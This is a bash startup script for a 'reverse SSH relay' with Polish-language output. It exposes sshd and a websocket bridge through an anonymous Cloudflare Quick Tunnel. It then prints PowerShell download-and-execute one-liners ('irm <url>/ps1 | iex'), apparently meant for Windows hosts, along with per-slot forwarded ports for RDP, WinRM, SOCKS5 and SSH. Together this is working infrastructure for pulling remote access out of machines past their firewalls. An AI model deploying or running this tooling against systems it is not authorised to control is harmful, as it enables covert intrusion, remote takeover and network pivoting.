#!/usr/bin/env bash
set -euo pipefail

mkdir -p /home/relay/.ssh /run/sshd /run/relay
ssh-keygen -A

PASS="${RELAY_PASS:-}"
if [ -z "$PASS" ]; then
  PASS="$(head -c 24 /dev/urandom | base64 | tr -dc 'A-Za-z0-9' | head -c 16)"
  PASS_SRC="auto-generated"
else
  PASS_SRC="RELAY_PASS env"
fi
printf 'relay:%s\n' "$PASS" | chpasswd

/usr/sbin/sshd -D -e -f /usr/local/etc/sshd_config &
SSHD_PID=$!

python3 /usr/local/bin/ws_bridge.py &
WS_PID=$!

rm -f /run/relay/public_url /tmp/cloudflared.log
touch /tmp/cloudflared.log

cloudflared tunnel --no-autoupdate --url http://127.0.0.1:8080 > /tmp/cloudflared.log 2>&1 &
CF_PID=$!

cleanup() {
  kill -TERM "$CF_PID" "$WS_PID" "$SSHD_PID" 2>/dev/null || true
}
trap cleanup TERM INT EXIT

echo "Starting Cloudflare Quick Tunnel (zero account, zero API key)..."
PUBLIC_URL=""
for _ in $(seq 1 40); do
  PUBLIC_URL="$(grep -oE 'https://[a-z0-9.-]+\.trycloudflare\.com' /tmp/cloudflared.log | grep -v '^https://api\.trycloudflare\.com$' | head -n 1 || true)"
  if [ -n "$PUBLIC_URL" ]; then
    break
  fi
  if ! kill -0 "$CF_PID" 2>/dev/null; then
    echo "ERROR: cloudflared exited early:" >&2
    cat /tmp/cloudflared.log >&2
    exit 1
  fi
  sleep 0.5
done

if [ -z "$PUBLIC_URL" ]; then
  echo "ERROR: could not obtain trycloudflare.com URL in time:" >&2
  cat /tmp/cloudflared.log >&2
  exit 1
fi

printf '%s\n' "$PUBLIC_URL" > /run/relay/public_url

echo ""
echo "=================================================================="
echo "  REVERSE SSH RELAY (Cloudflare Quick Tunnel) — GOTOWY"
echo "=================================================================="
echo "  Strona z gotowcami : ${PUBLIC_URL}"
echo "  One-liner Slot 1   : irm ${PUBLIC_URL}/ps1 | iex"
echo "  One-liner Slot 2   : irm ${PUBLIC_URL}/ps2 | iex"
echo "  One-liner Slot 3   : irm ${PUBLIC_URL}/ps3 | iex"
echo "  User / Haslo (${PASS_SRC}): relay / ${PASS}"
echo "------------------------------------------------------------------"
echo "  Porty na Twoim komputerze (127.0.0.1):"
echo "    Slot 1: RDP 13389 | WinRM 15985 | SOCKS5 11080 | SSH 12222"
echo "    Slot 2: RDP 23389 | WinRM 25985 | SOCKS5 21080 | SSH 22222"
echo "    Slot 3: RDP 33389 | WinRM 35985 | SOCKS5 31080 | SSH 32222"
echo "=================================================================="
echo ""

wait -n "$CF_PID" "$WS_PID" "$SSHD_PID"
